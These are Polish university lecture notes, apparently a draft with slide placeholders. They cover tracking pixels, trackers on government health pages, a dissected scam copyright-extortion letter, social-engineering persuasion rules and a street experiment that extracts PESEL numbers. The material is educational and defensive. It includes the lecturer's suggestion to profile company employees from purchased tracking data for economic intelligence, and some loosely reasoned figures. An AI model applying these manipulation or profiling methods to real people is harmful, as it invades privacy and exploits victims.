Jeśli ktoś monitoruje ruch DNS (np. dostawca internetu, administrator sieci firmowej, atakujący w publicznej sieci WiFi), może zbierać te informacje i tworzyć profile aktywności użytkowników.

## TRACKERY I PIKSELE ŚLEDZĄCE

### Jeden piksel jako narzędzie śledzenia

**[WSTAW TUTAJ: 0__3_.pdf, page 16 - Fragment kodu strony z trackerami Facebook]**

Wykładowca pokazał bardzo interesujący przykład zaawansowanego śledzenia użytkowników - **pojedynczy piksel graficzny** osadzony w treści strony internetowej. To ilustruje, jak daleko posunięte są techniki monitorowania użytkowników.

Na slajdzie 16 widzimy fragment kodu źródłowego strony internetowej. W drzewie DOM (Document Object Model) strony widoczne są różne domeny, z którymi strona się komunikuje:
- top
- niebezpiecznik.pl
- ajax.googleapis.com
- connect.facebook.net
- localhost
- s.w.org
- static.cloudflareinsights.com
- stats.g.doubleclick.net

Szczególnie interesujący jest fragment pokazujący komunikację z Facebookiem. Widać parametry zawierające:
- `id=1723237601744858`
- `ev=Microdata` i `ev=PageView`
- `dl=https%3A%2F%2Fniebezpiecznik.pl%2F`

W prawej części ekranu widzimy szczegóły pobieranego pliku GIF – "pobrany plik gif":
```
General
Complete name: E:\pobrany plik gif
Format: GIF
Format/Info: Graphics Interchange Format
File size: 44.0 Bytes

Image
Format: GIF
Format/Info: Graphics Interchange Format
Format profile: 89a
Width: 1 pixel
Height: 1 pixel
```

To jest dokładnie to, o czym mówił wykładowca. Firmy osadzają w swoich stronach **plik GIF o rozmiarze 1×1 piksel**, który jest praktycznie niewidoczny dla użytkownika (jeden piksel na współczesnym ekranie jest niemożliwy do zauważenia gołym okiem). Ten plik waży 44 bajty.

### Matematyka piksela śledzącego

Wykładowca przeprowadził interesującą analizę matematyczną: **44 bajty to 44 × 8 = 352 bity informacji**.

Co to oznacza? Że w tym jednym pikselu można zakodować identyfikator mogący przyjąć 2^352 różnych wartości. To astronomicznie duża liczba – znacznie większa niż liczba atomów we wszechświecie! W praktyce oznacza to, że można przypisać unikalny identyfikator dla każdej odwiedzonej strony na całym świecie, przez wszystkich użytkowników, przez wszystkie czasy – i nadal zostanie miejsce.

Zastosowania:
1. **Odnotowanie odwiedzin** – sam fakt pobrania tego piksela informuje serwer, że użytkownik załadował stronę
2. **Adres IP użytkownika** – automatycznie rejestrowany przy pobieraniu pliku
3. **Identyfikacja strony** – wartość zakodowana w pikselu może jednoznacznie określać, która strona została odwiedzona
4. **Śledzenie nawigacji** – jeśli umieścić różne piksele na różnych podstronach, można śledzić, które części serwisu użytkownik odwiedza

### Skąd ten przykład?

Wykładowca przyznał, że ten konkretny piksel pochodzi z **Niebezpiecznika** – popularnego polskiego bloga o bezpieczeństwie informatycznym. To ironia sytuacji: serwis piszący o zagrożeniach dla prywatności sam używa narzędzi śledzących swoich czytelników.

Wykładowca wspomina: "Wtedy, parę lat temu, dużo się rozpisywali niebezpiecznicy o tym, jak to tam różne strony mają użytkować te wyskakujące okienka. Pomyślałem: 'zobaczymy czy Niebezpiecznik rzeczywiście jest aż taki czysty'. Przejrzałem stronę i to akurat z Niebezpiecznika jest zdjęty GIF. Nie uwzględnił tego oczywiście w ostrzeżeniach dla klienta, że tego typu telemetria występuje."

To pokazuje szerszy problem: nawet strony zajmujące się prywatnością i bezpieczeństwem często muszą korzystać z narzędzi analitycznych, które śledzą użytkowników. Czasem jest to konieczność biznesowa (np. do udowodnienia reklamodawcom wartości miejsca reklamowego), czasem wynika z używania gotowych platform (np. WordPress z pluginami, które automatycznie dodają trackery).

### Możliwości rozbudowy systemu śledzenia

Wykładowca zasugerował, jak system ten można by rozbudować:
- **Dwa piksele** – zwiększyłyby przestrzeń identyfikatorów do 2^(2×352) = 2^704 wartości
- **Piksele na każdej podstronie** – pozwoliłyby śledzić dokładną ścieżkę użytkownika przez serwis
- **Różne wartości dla różnych głębokości** – można by określić, jak głęboko użytkownik zagłębia się w treść

Zastosowanie w praktyce:
"To może być powiązane również z zainteresowaniem określonym produktem czy treścią." Jeśli użytkownik wielokrotnie odwiedza strony dotyczące konkretnego produktu, spędza na nich dużo czasu, przewija je w dół (co można wykryć przez umieszczenie pikseli w różnych miejscach strony) – to wszystko wskazuje na wysokie zainteresowanie. Taka informacja jest bardzo cenna dla reklamodawców.

### Wywiad gospodarczy oparty na Big Data

Wykładowca przeszedł do omówienia bardzo ciekawego zastosowania Big Data: **wywiadu gospodarczego**.

Tradycyjnie wywiad gospodarczy wymagał:
- Wysłania agenta do firmy konkurencyjnej
- Przekupienia pracownika
- Włamania do biura
- Podsłuchów
- Przeszukiwania śmieci (dumpster diving)

To wszystko było kosztowne, ryzykowne i czasochłonne.

**Nowoczesne podejście wykorzystujące Big Data:**

Wykładowca wyjaśnił kluczową obserwację: "Pracownicy firm nie są w próżni rzeczywistości, są osobami prywatnymi też. To znaczy, że to, co się dzieje w firmach – jeżeli na przykład pracownik dostanie problem do rozwiązania, to on tam zaczyna poszukiwać rozwiązania w różnych miejscach."

Co za tym idzie:
1. **Pracownik ma problem techniczny** – np. jak zintegrować określoną technologię A z technologią B
2. **Szuka rozwiązania w internecie** – odwiedza fora, Stack Overflow, dokumentację, blogi techniczne
3. **Jego aktywność jest śledzona** – przez trackery, cookies, piksele śledzące
4. **Dane trafiają do brokerów** – którzy sprzedają je hurtowo
5. **Analiza danych ujawnia projekty** – przez zestawienie wyszukiwań grupy pracowników z jednej firmy można odkryć, nad czym pracują

Przykład:
- 10 pracowników z firmy XYZ równocześnie intensywnie wyszukuje informacji o technologii blockchain, smart contracts, Ethereum
- 5 z nich szuka informacji o integracjach z systemami bankowymi
- 3 szuka dokumentacji regulacji prawnych dotyczących kryptowalut w Europie
- **Wniosek:** Firma XYZ prawdopodobnie pracuje nad platformą blockchain do usług finansowych

I to wszystko bez wysyłania ani jednego agenta, bez włamań, bez ryzyka prawnego. Wystarczy kupić odpowiednie zbiory danych i przeanalizować je.

Wykładowca podsumowuje: "Kiedyś trzeba było wysłać osobę, ta osoba musiała się tam zakręcić albo pociągnąć za język, żeby jakiś tajny materiał wyciągnąć. Tutaj jest znacznie taniej i prościej. Po prostu operujemy na zbiorze danych, który możemy zakupić."

I dodaje prowokacyjnie: "Gdyby ktoś z państwa miał pomysł na biznes po skończeniu studiów i zająć się wywiadem gospodarczym, to bardzo fajne jest narzędzie, żeby taką Big Datę wykorzystać do dowiedzenia się o bardzo specyficznych projektach, które są w różnych firmach prowadzone."

## SERWISY PUBLICZNE I TRACKERY

### Skandal trackerów w serwisach rządowych

Wykładowca poruszył bardzo kontrowersyjny temat: **śledzenie użytkowników w serwisach publicznych finansowanych z pieniędzy podatników**.

Logika jest następująca:
1. Serwisy rządowe (gov.pl, ministerstwa, urzędy) są finansowane z budżetu państwa
2. Budżet państwa pochodzi z podatków obywateli
3. Ergo: my finansujemy te serwisy
4. Mimo to, te serwisy osadzają trackery firm prywatnych, często zagranicznych
5. Te trackery profilują nas i sprzedają nasze dane
6. **My płacimy za to, żeby nas śledzić**

Dodatkowo, wykładowca zwraca uwagę na paradoks: jeśli te trackery generują przychody (a generują, bo firmy płacą za dane), to **dlaczego te przychody nie trafiają do budżetu państwa?** Skoro to nasze pieniądze sfinansowały infrastrukturę umożliwiającą zbieranie danych, to profity z ich sprzedaży powinny wrócić do nas (przez budżet państwa).

**[WSTAW TUTAJ: 0__3_.pdf, page 17 - Trackery na stronach rządowych różnych krajów]**

Wykładowca pokazał raport z 2019 roku, który przeanalizował serwisy rządowe w różnych krajach europejskich pod kątem obecności trackerów. Raport prawdopodobnie został zainicjowany przez Francję. Na slajdzie 17 widzimy tabelę pokazującą, które firmy śledzące były obecne na stronach rządowych.

Z Polski nikogo nie było przy tworzeniu tego raportu, więc wykryto tylko dwa serwisy ze śled.zącymi (co oczywiście nie odzwierciedla prawdziwej skali problemu – jest ich znacznie więcej). 

Tabela pokazuje trackery pogrupowane według:
- **Tracking domain** (Domena śledząca) - firma/serwis wykonujący śledzenie
- **Tracking company** (Firma śledząca) - właściciel technologii

Przykłady firm obecnych na stronach rządowych:
- **Doubleclick.net** - Google Inc (obecnie Google LLC)
- **Googleadservices.com** - Google Inc
- **Facebook.com** - Facebook Inc
- **Google.com** - Google Inc
- **Youtube.com** - Google Inc
- **Accounts.google.com** - Google Inc
- **Twitter.com** - Twitter INC
- **Doubleclick.net** - Google Inc

I wiele, wiele innych. Widać wyraźnie dominację Google (który pojawia się w różnych formach) oraz obecność innych amerykańskich gigantów technologicznych.

Wykładowca komentuje: "Właściwie Francuzi, Włosi, Brytyjczycy, ale u nas nie odbiega to od tej ilości. Gdybyśmy zrobili taki raport w zakresie tego, co jest w necie, to pewnie by wyglądało w ten sposób."

I sugeruje temat pracy dyplomowej: "Znów temat pracy dyplomowej. Fajny do tego, żeby taki raport powstał, nawet z wykorzystaniem tego, żeby upublicznić i pokazać, że nasze pieniądze idą na coś, na co byśmy nie chcieli."

### Jakie dane zbierano ze stron zdrowotnych?

**[WSTAW TUTAJ: 0__3_.pdf, page 18 - Tematy zdrowotne śledzone przez trackery]**

Jeszcze bardziej niepokojąca była druga część raportu. Autorzy przeanalizowali **treść stron, na których znajdowały się trackery**. Okazało się, że śledzono użytkowników odwiedzających strony rządowe dotyczące bardzo wrażliwych tematów zdrowotnych.

Na slajdzie 18 widzimy tabelę pokazującą tematy w różnych językach (UK, Ireland, Spain, France, Italy, Germany). Kategorie obejmują:

**HIV:**
- UK: "I have HIV, now what?", "What are the symptoms of HIV?", "How do I know if I have HIV?"
- Ireland: "I have HIV, now what?", "What are the symptoms of HIV?", "How do I know if I have HIV?"
- Spain: "Tengo SIDA ¿qué hago?", "¿Cuáles son los síntomas del SIDA?", "¿Cómo sé si tengo SIDA?"
- France: "J'ai le vih que faire?", "Quels sont les symptômes du VIH?", "Comment savoir si j'ai le VIH?"
- Italy: "Ho l'hiv che fare?", "Quali sono i sintomi di HIV?", "Come sapere se ho l'hiv?"
- Germany: "Ich habe HIV, was mache ich?", "Was sind die Symptome von HIV?", "Woher weiß ich, ob ich HIV habe?"

**Pregnancy (Ciąża):**
- Pytania o prawa do urlopu macierzyńskiego
- Pytania o przerwanie ciąży
- Inne tematy związane z ciążą

**Mental Illness (Choroby psychiczne):**
- Oznaki chorób psychicznych
- Jak rozpoznać lęk
- Symptomy depresji poporodowej
- Inne tematy zdrowia psychicznego

**Alcoholism (Alkoholizm):**
- Pomoc dla rodzin alkoholików
- Leczenie uzależnienia od alkoholu
- Oznaki bycia alkoholikiem

**Cancer (Rak):**
- "Mam raka, co teraz?"
- Wskaźniki przeżywalności dla raka
- Ubezpieczenie dla pacjentów onkologicznych

Wykładowca komentuje: "Czyli właściwie dosyć delikatne rzeczy, o których pewnie użytkownicy nie chcieliby rozmawiać, a które zostają niestety upublicznione, bo następuje profilowanie."

Wyobraźmy sobie implikacje:
- **Osoby z HIV** – mogą być dyskryminowane przez pracodawców, ubezpieczycieli
- **Kobiety szukające informacji o aborcji** – w krajach, gdzie jest to kontrowersyjne, mogą być śledzone
- **Osoby z problemami psychicznymi** – mogą mieć trudności z uzyskaniem ubezpieczenia, zatrudnienia
- **Osoby z rakiem** – mogą być targetowane przez firmy oferujące "cudowne leczenie"
- **Alkoholicy** – podobnie jak wyżej

A wszystko to dzieje się poprzez **strony rządowe, które mają służyć obywatelom**, a nie korporacjom zbierającym dane.

### Dlaczego to się dzieje?

Wykładowca wyjaśnia: "To się dzieje dlatego, że nasza ziemia się skurczyła bardzo i dostęp jest już bardzo prosty."

Co to znaczy? W erze przed internetem:
- Żeby śledzić kogoś, kto szukał informacji o HIV, trzeba było fizycznie obserwować, do jakich bibliotek chodzi, jakie książki wypożycza
- To wymagało ogromnych zasobów i było praktycznie niemożliwe na dużą skalę

Teraz:
- Wystarczy osadzić kawałek kodu JavaScript na stronie
- Automatycznie zbiera dane o wszystkich odwiedzających
- Koszt krańcowy śledzenia dodatkowej osoby: praktycznie zero
- Można śledzić miliony ludzi jednocześnie

"Dostęp jest już bardzo prosty" – techniczne bariery zniknęły. Każdy programista potrafi w 5 minut dodać Google Analytics do strony. Ale implikacje etyczne i prawne tego działania są ogromne.

## SOCJOTECHNIKA I INŻYNIERIA SPOŁECZNA

### Definicja i historia

Wykładowca przeszedł do omówienia tematu **socjotechniki** (inżynierii społecznej) – technik manipulacji psychologicznej używanych do wyłudzania informacji, dostępu lub wymuszania określonych działań.

Kluczowa obserwacja: **"Socjotechnika czy inżynieria społeczna jest pojęciem, które było, tylko się kanały zmieniły."**

Ewolucja kanałów socjotechniki:
1. **Poczta fizyczna** (lata 80-90 XX wieku) – listy z fałszywymi wezwaniami, fakturami, ankietami
2. **Email** (lata 90-2000) – spam, phishing, fałszywe wiadomości od banków
3. **Telefon** (lata 2000-obecnie) – tzw. vishing (voice phishing), podszywanie się pod banki, urzędy, policję
4. **Wideo w czasie rzeczywistym** (obecnie i przyszłość) – deepfake'i pozwalające podszywać się pod konkretne osoby

**[WSTAW TUTAJ: 0__3_.pdf, page 19 - Przykład socjotechnicznego pisma]**

Wykładowca pokazał przykład socjotechnicznego pisma, które krążyło w Polsce. Na slajdzie 19 widzimy skan rzeczywistego dokumentu:

```
Lex Superior™
[logo kancelarii]

Kancelaria Prawa Własności Intelektualnej LEX SUPERIOR SP. Z O.O.
ul. Jaśkowa Dolina 132/11 80-286 Gdańsk, KRS: 0000468496 NIP: 586-225-26-19 REGON: 221961323
Sąd Rejonowy Gdańsk - Północ, VII Wydział Gospodarczy, Kapitał zakładowy: 50 000.00 PLN

tel.: 70 820 88 66*
e-mail: kancelaria@lexsuperior.pl

Sygnatura sprawy: PK/15/17933/17933                    Gdańsk, dnia 27 marca 2015 roku

[kod kreskowy]
Data nadania: 27 03 2015 r

R [kod kreskowy]
(00) 7 5900773 1 07555590 3

PRZEDSĄDOWE WEZWANIE DO ZAPŁATY
LUB DO ZŁOŻENIA WYJAŚNIEŃ W SPRAWIE POPEŁNIONEGO PRZESTĘPSTWA

Działając jako pokrzywdzony posiadacz majątkowych praw autorskich nabytych na podstawie licencji wyłącznej, niniejszym wzywamy Pana do zapłaty w terminie 7 dni, odszkodowania polubownego w wysokości 750,00 PLN tytułem naprawienia szkody wyrządzonej w wyniku bezprawnego rozpowszechniania w sieci BitTorrent następującego utworu audiowizualnego:
```

### Anatomia ataku socjotechnicznego

Wykładowca szczegółowo przeanalizował to pismo, wyjaśniając, jakie techniki manipulacji zostały w nim użyte:

**1. Dźwiękonaśladowcza nazwa firmy:**
"Kancelaria Prawa Własności Intelektualnej LEX SUPERIOR SP. Z O.O."

Wykładowca zwraca uwagę: "To jest dźwiękonaśladowcza struktura, która ma uwiarygodnić, bo to jest spółka z o.o. Niczym się nie różni od tej firmy, która sprzedaje pietruszkę czy marchewkę na rynku. Po prostu jest to dźwiękonaśladowcza struktura, która ma uwiarygodnić działanie."

Innymi słowy: każdy może założyć spółkę z nazwą brzmiącą poważnie i oficjalnie. Samo istnienie KRS, NIP, REGON nie oznacza, że firma ma prawo wystawiać takie wezwania.

**2. Profesjonalny wygląd dokumentu:**
- Logo firmy
- Dane rejestrowe (KRS, NIP, REGON)
- Sygnatura sprawy
- Kod kreskowy (który nic nie znaczy, ale wygląda oficjalnie)
- Data nadania

Wszystko to ma stworzyć wrażenie legalnego, urzędowego dokumentu.

**3. Presja czasowa:**
"Wzywamy Pana do zapłaty w terminie **7 dni**"

Wykładowca wyjaśnia: "Zawsze starają się przy ataku socjotechnicznym, żebyśmy nie zwracali uwagi na szczegóły. Tutaj taki szczegół występuje. Stąd zazwyczaj jest duży parcie na czas. Tu, ze względu na to, że to była wersja papierowa, to było 7 dni."

7 dni to wystarczająco mało, żeby człowiek się zestresował i poczuł presję, ale wystarczająco dużo, żeby dokumentowi wydawał się wiarygodny (zbyt krótki termin, np. 24 godziny, wzbudziłby podejrzenia).

**4. Kwota 750 zł:**
"Odszkodowania polubownego w wysokości **750,00 PLN**"

To kwota starannie dobrana:
- Wystarczająco duża, żeby była dotkliwa
- Wystarczająco mała, żeby wielu ludzi wolało zapłacić niż ryzykować proces sądowy
- Poniżej progu, przy którym większość ludzi zasięgnęłaby porady prawnika

**5. Wykorzystanie legalnej luki:**
**[WSTAW TUTAJ: 0__3_.pdf, page 20 - Wyjaśnienie mechanizmu prawnego]**

Na slajdzie 20 widzimy kontynuację dokumentu, która ujawnia, jak sprytnie wykorzystano system prawny:

Pismo dotyczy "użycia sieci BitTorrent" i "bezprawnego rozpowszechniania utworu audiowizualnego". Wykładowca wyjaśnia kluczowy mechanizm:

"Sieć ta [BitTorrent] jest siecią ciekawą, ponieważ jednokierunkowo jak ściągamy, to nic nam nie grozi, natomiast niestety ta sieć działa dwukierunkowo, czyli ta treść może być udostępniana, a udostępnianie może być karane."

Mechanizm działania BitTorrent:
1. Użytkownik A pobiera plik (film, muzykę)
2. Podczas pobierania, automatycznie udostępnia już pobrane fragmenty innym użytkownikom
3. To udostępnianie może być interpretowane jako "rozpowszechnianie" w rozumieniu prawa autorskiego

Firma Lex Superior:
1. Celowo udostępniła plik w sieci BitTorrent
2. Zanotowała adresy IP wszystkich, którzy go pobierali (i automatycznie udostępniali)
3. Zgłosiła sprawę na policję

Fragment z pisma:
```
Wykorzystując specjalistyczne narzędzia informatyki śledczej, umożliwiające monitorowanie naruszeń w sieci BitTorrent (hash aplikacji 30c224e4a3ed87c0963b9d09b5b4458e), udokumentowano proceder bezprawnego rozpowszechniania wskazanego powyżej utworu audiowizualnego przy użyciu oznaczonego łącza internetowego.

W wyniku zakończonego w fazie in rem dochodzenia przeprowadzonego przez Komendę Miejską Policji w Olsztynie (sygn. akt I Ds. 1180/14), ustalono, iż abonentem korzystającym w chwili dokonania czynu zabronionego z łącza internetowego użytego do popełnienia przestępstwa jest:
```

Wykładowca sprawdził i potwierdził: "Sygnatura akt w Olsztynie funkcjonuje, sprawdziłem. Komenda Miejska Policji w Olsztynie rzeczywiście przeprowadziła dochodzenie w zakresie tego, do jakich punktów dostępowych ten plik w sieci BitTorrent został dostarczony i z których to był pobierany."

**Genialny (choć nieetyczny) plan:**
1. Firma zgłasza sprawę na policję
2. Policja, zgodnie z procedurą, musi przeprowadzić dochodzenie
3. W toku dochodzenia identyfikuje użytkowników na podstawie adresów IP
4. Wszystkie dane zebrane przez policję są dostępne dla "pokrzywdzonego" (czyli firmy Lex Superior)
5. **Firma ma gotową listę osób do zastraszenia, zebr<w>aną przez państwową instytucję!**

Wykładowca komentuje: "Pytanie: po co to zgłosiła ta firma na policję? Bo prawo niestety nie zmienia się tak szybko i w tym systemie prawnym policja musiała podjąć działania. A w toku dokumentacji jest tak, że wszystkie dane do wszystkich osób zainteresowanych są dosyłane. Więc firma miała gotowego klienta w postaci policji do zbierania danych osób, do których ma wysłać te pisemka."

Na końcu pisma, na slajdzie, widać "POUCZENIE":
```
W związku z popełnionym przestępstwem, kancelaria Lex Superior prowadzi wewnętrzne postępowanie wyjaśniające o sygnaturze PK/15/17933/17933, którego celem jest:
```

I załączony czek do wypełnienia na kwotę 750 PLN.

### Reguly socjotechniczne

**[WSTAW TUTAJ: 0__3_.pdf, page 21 - Fundamentalne reguły socjotechniczne]**

Wykładowca przeszedł do systematycznego omówienia fundamentalnych reguł socjotechniki. Na slajdzie 21 widzimy ich listę:

**1. Reguła wzajemności** – mówi o tym, że w odpowiedzi na dobro (pomoc, wsparcie, podarunek) otrzymane od kogoś czujemy natychmiastową i nieodpartą chęć odwdzięczenia.

Przykłady zastosowania:
- Bezpłatne próbki w marketach – po skosztowaniu czujemy się zobowiązani do kupienia produktu
- "Darmowe" bonusy przy zakupie – czujemy się w długu wobec sprzedawcy
- Pomoc oferowana przez sprzedawcę – trudniej nam później odmówić zakupu

Wykładowca ostrzega: "Stąd pewnie promocje w marketach, które nas poczęstują. Jak już wyciągniecie rękę, to przepadliście, bo zaczyna efekt dopaminy rosnąć i trzeba przypomnieć sobie wykład i wtedy wycofać rękę."

Mechanizm biologiczny: kiedy otrzymujemy coś, nasz mózg wydziela dopaminę (hormon przyjemności). Następnie, aby utrzymać ten stan, jesteśmy skłonni do rewanżu.

**2. Reguła konsekwencji** – w myśl niej, angażując się w coś będziemy dążyć do realizacji zamierzonego celu (impuls aktywujący).

To bardzo niebezpieczna reguła, ponieważ wykorzystuje ludzką potrzebę spójności i konsekwencji w działaniu. Kiedy już zrobimy pierwszy krok w jakimś kierunku, czujemy psychologiczny przymus kontynuowania, nawet jeśli zaczniemy mieć wątpliwości.

Zastosowanie:
- "Efekt stopy w drzwiach" (foot-in-the-door) – najpierw prosimy o małą przysługę, potem o coraz większe
- Stopniowe eskalacje – najpierw bezpieczne pytanie, potem coraz bardziej inwazyjne
- Złożone procesy – raz rozpoczęty formularz, ludzie czują przymus dokończenia

Wykładowca podkreśla: "Impuls aktywujący tą regułę jest bardzo niebezpieczny, ponieważ jest związany z głębokim profilowaniem użytkownika. W momencie, kiedy ten użytkownik jest sprofilowany, to w momencie, kiedy zacznie się działanie w zakresie socjotechniki w dłuższym okresie czasu, on nie jest w stanie normalnie myśleć."

**3. Reguła dowodu społecznego** – zgodnie z nią łatwiej jest nas przekonać do czegoś, jeśli zostanie udowodnione, że inni również tak myślą lub się zachowują.

Wykładowca wyjaśnia ewolucyjne pochodzenie tej reguły: "Jest to naturalna cecha wbudowana w nasze DNA. Wiecie państwo dlaczego? Bo kiedyś, kiedy była sawanna i lew zaczął ryczeć, to ci, którzy zbyt długo myśleli i nie uciekali razem z grupą, nie mogli przekazać tego DNA. Więc ci, co uciekali i szybko zaczęli robić to, co grupa, zaczęli przekazywać DNA."

Zastosowania:
- "9 na 10 dentystów poleca" – odwołanie do opinii większości
- Liczniki "Już 10,000 osób kupiło" – pokazanie, że inni ufają
- Opinie i recenzje – szczególnie te fałszywe, ale brzmiące wiarygodnie
- Sondaże wyborcze – mogą wpływać na wyniki przez pokazanie, kto "wygrywa"

**4. Reguła sympatii** – jeśli kogoś lubimy to dużo chętniej ulegamy jego prośbom niż osób dla nas obojętnych.

Dlatego w reklamach występują znani aktorzy, sportowcy, celebryci. Dlatego sprzedawcy starają się być mili i uprzejmi. Dlatego scamerzy często spędzają tygodnie na budowaniu relacji z ofiarą przed wykonaniem właściwego ataku.

**5. Reguła autorytetu** – mówi, że trudno sprzeciwiać się komuś kto wydaje się lub jest „postawiony wyżej" niż my lub wydaje się mądrzejszy, doświadczony.

Wykładowca proponuje rozwiązanie: "Stąd pewnie te 'gadające głowy' w mediach. Ja zawsze mówię: można przełamać tą regułę. Wystarczy zadawać pytania. Zadając pytania, dochodzimy do pewnego konsensusu, poziomu informacji – nie mówię, że wiedzy, ale informacji – która jest uzgodnieniem stanowisk pomiędzy dwiema osobami. Wtedy jest ta reguła autorytetu przełamana."

Mechanizm:
- Zadawanie pytań zmusza "autorytet" do wyjaśniania
- Podczas wyjaśniania często okazuje się, że wiedza nie jest tak głęboka
- Równocześnie sami się uczymy, co zmniejsza różnicę kompetencji

**6. Reguła niedostępności** – zgodnie z nią, wzrasta przekonanie o wartości czegoś, co jest czasowo lub długotrwale niedostępne.

Klasyczne techniki marketingowe:
- "Tylko dziś!"
- "Ostatnie sztuki!"
- "Limitowana edycja"
- "Dostępne tylko dla wybranych"

**7. Reguła wartości** – zwana też regułą maksymalizacji własnego zysku – w rzeczy wartościowe walczymy chętniej i częściej niż o te mniej wartościowe.

Często działa w połączeniu z regułą niedostępności. Coś, co jest rzadkie lub trudno dostępne, automatycznie postrzegamy jako bardziej wartościowe, nawet jeśli obiektywna wartość nie jest większa.

Wykładowca komentuje: "Tak działa reguła wartości i reguła niedostępności."

Kluczowa uwaga na koniec: **"Socjotechnika nie jest domeną działania celowego. Socjotechnika również jest domeną działania podświadomego – niektórzy podświadomie używają socjotechniki."**

To ważne spostrzeżenie. Nie każdy, kto stosuje techniki socjotechniczne, robi to świadomie i manipulacyjnie. Wielu ludzi naturalnie, w toku życia społecznego, nauczyło się pewnych wzorców komunikacji, które są efektywne. Sprzedawca, który jest naturalnie sympatyczny i pomocny, nieświadomie wykorzystuje regułę sympatii i wzajemności, nawet jeśli nigdy nie słyszał o socjotechnice.

### Demonstracja w praktyce - eksperyment uliczny

Wykładowca pokazał fragment materiału wideo z eksperymentu przeprowadzonego przez portal NaTemat.pl, który doskonale ilustruje działanie reguł socjotechnicznych:

**Część 1: Bezpośrednie pytanie (nie działa)**

Dziennikarz podchodzi do ludzi na ulicy i pyta wprost:
- "Czy podałaby mi pani swój numer PESEL?"
- "Czy podałby pan swój numer PESEL?"

Odpowiedzi:
- "Nie."
- "A nie, nie, nie, nie podałam."
- "Nie."
- "Tak, nie podałam."

Wykładowca komentuje: "Okej, w tej turze jest 1:0 dla przechodniów."

**Część 2: Zmiana formulacji (działa!)**

Dziennikarz zmienia podejście i pyta:
- "Mam pytanie, czy byłaby pani w stanie tak na szybko podać swój PESEL z pamięci?"
- "Czy jest pani w stanie podać swój PESEL z pamięci?"

I ludzie zaczynają podawać:
- "9511..."
- [kolejne osoby podają swoje PESEL]

Co się zmieniło? **Formulacja pytania!** 

Pierwsze pytanie ("Czy podałby pan swój PESEL?") aktywuje alarmy bezpieczeństwa – "Po co mu mój PESEL? Co z nim zrobi?"

Drugie pytanie ("Czy jest pan w stanie podać swój PESEL z pamięci?") brzmi jak test pamięci, wyzwanie, zagadka. Aktywuje się:
- **Reguła wartości** – chcemy pokazać, że jesteśmy wartościowi, że pamiętamy ważne rzeczy
- **Efekt rywalizacji** – podświadomie traktujemy to jako test, który chcemy zdać

**Część 3: Podstęp z podpisem**

Dziennikarz prosi o:
- "Nazwisko panieńskie matki?"
- "Imię i nazwisko?"
- "Proszę się podpisać."

I ludzie podają te informacje i się podpisują!

**Efekt połączony:** PESEL + nazwisko panieńskie matki + podpis = wszystko, czego potrzeba do kradzieży tożsamości, założenia konta bankowego, wyrobienia karty kredytowej itp.

Wykładowca podsumowuje: "Bo jest kilka reguł, które stosowane naprzemiennie, czy też w sekwencji, powodują, że nasza percepcja, zwłaszcza kiedy jesteśmy wytrąceni ze stanu równowagi, to przestaje funkcjonować. Później się zastanawiamy, co my robiliśmy, przecież..."

### Narzędzia obrony przed socjotechniką

Wykładowca był szczery: **"Socjotechnika jest czymś, na co nie jesteśmy odporni. Ja nie jestem odporny, państwo nie są odporni."**

Jedyne co możemy zrobić to **"podnieść poprzeczkę, przy której nasza percepcja przestanie wychwytywać socjotechnikę."** Innymi słowy, możemy utrudnić zadanie atakującemu, ale nie możemy się całkowicie zabezpieczyć.

Metody obrony:
1. **Świadomość** – znajomość technik socjotechnicznych pomaga je rozpoznać
2. **Zwolnienie tempa** – opór przeciw presji czasowej; "Muszę się zastanowić", "Oddzwonię jutro"
3. **Zadawanie pytań** – przełamuje regułę autorytetu, daje czas na zastanowienie
4. **Procedury** – w firmach: jasne procedury, kto może żądać jakich informacji
5. **Weryfikacja** – oddzwonienie na oficjalny numer (nie ten podany przez dzwoniącego!)
6. **Sceptycyzm** – zdrowa nieufność, szczególnie przy ofertach "zbyt dobrych, by były prawdziwe"

## KOMUNIKACJA NIEWERBALNA

**[WSTAW TUTAJ: 0__3_.pdf, page 22 - Komunikacja interpersonalna]**

Wykładowca zwrócił uwagę na fakt, że większość komunikacji między ludźmi odbywa się na poziomie **niewerbalnym**, czyli bez słów. Na slajdzie 22 widzimy definicję i podział:

**"komunikacja"** – łac. *Communicatio* – łączność, wymiana, rozmowa.

Komunikacja dzieli się na:
1. **Komunikacja werbalna** – oparta na słowie
2. **Komunikacja niewerbalna** – przekaz bezsłowny

Komunikacja niewerbalna obejmuje:
- Ruchy ciała (mimika, kinezjetyka, kontakt wzrokowy, gesty)
- Wygląd (ubiór, fryzura, makijaż)
- Przestrzeń osobista (jak blisko do kogoś podchodzimy)
- Dotyk
- Zapach
- Ton głosu, tempo mówienia, głośność

Badania pokazują, że aż **60-80% komunikacji to komunikacja niewerbalna**. Słowa stanowią tylko 20-40% przekazu.

**[WSTAW TUTAJ: 0__3_.pdf, page 23 - Komunikacja niewerbalna - rozpoznawanie emocji]**

Na slajdzie 23 widzimy przykłady rozpoznawania emocji i intencji na podstawie komunikacji niewerbalnej:
- Telefon z rozpoznawaniem emocji użytkownika
- Strony internetowe analizujące uwagę użytkownika
- Analiza twarzy ("Face Front") rozpoznająca emocje: Angry, Happy, Sad
- Systemy śledzące ruch gałek ocznych
- AI analizująca kod i zachowanie programisty

Wykładowca podkreśla: **"Systemy nauczymy się tę cechę interpretować, chociażby w zakresie tego, w jaki sposób interpretowana jest mimika twarzy."**

Co więcej: **"A przecież kamerki w tej chwili macie państwo na siebie skierowane, więc feedback tego, co jest wyświetlane na ekranie, daje możliwość interpretacji komunikacji niewerbalnej – w jaki sposób reagujemy na treść, która do nas została przesłana."**

To bardzo istotna obserwacja w kontekście zdalnej edukacji i pracy. Systemy videokonferencyjne mogłyby (i prawdopodobnie niektóre już to robią) analizować:
- Czy użytkownik patrzy na ekran czy gdzieś indziej
- Jakie emocje wyraża jego twarz
- Jak często się porusza
- Czy jest zaangażowany czy znudzony

### Manipulacja emocjonalna przez algorytmy

Wykładowca ostrzega: **"Proszę się nie dziwić pewnym zjawiskom, które mogą wyśrubować stan emocjonalny. Ten stan emocjonalny jest zależny od paru składników organicznych, które nam się wydzielają w mózgu w interakcji z treściami, które do nas docierają."**

Mowa o **neurochemii emocji**:
- **Dopamina** – hormonu nagrody, motywacji
- **Serotonina** – hormonu szczęścia
- **Kortyzol** – hormonu stresu
- **Adrenalina** – hormonu podniecenia, strachu
- **Endorfiny** – naturalnych opioidów, euforia

Algorytmy mediów społecznościowych **świadomie manipulują tymi reakcjami**:
- Pokazują treści wywołujące gniew (kortyzol, adrenalina) – bo gniewne osoby więcej klikają i komentują
